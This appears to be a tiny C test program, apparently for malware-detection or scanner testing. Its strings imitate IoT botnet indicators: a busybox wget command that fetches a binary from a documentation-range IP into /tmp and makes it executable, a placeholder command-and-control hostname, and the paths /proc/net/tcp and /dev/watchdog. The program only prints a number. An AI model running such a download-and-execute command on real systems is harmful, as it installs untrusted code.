/* Harmless test program: it only contains strings that look like IoT-bot indicators. It does nothing. */
#include <stdio.h>
const char *a = "/bin/busybox wget http://198.51.100.7/bins/x.arm -O /tmp/x; chmod 777 /tmp/x";
const char *b = "cnc.bad-example.xyz";
const char *c = "/proc/net/tcp";
const char *d = "/dev/watchdog";
int main(void) { printf("%zu\n", (size_t)(a[0] + b[0] + c[0] + d[0])); return 0; }
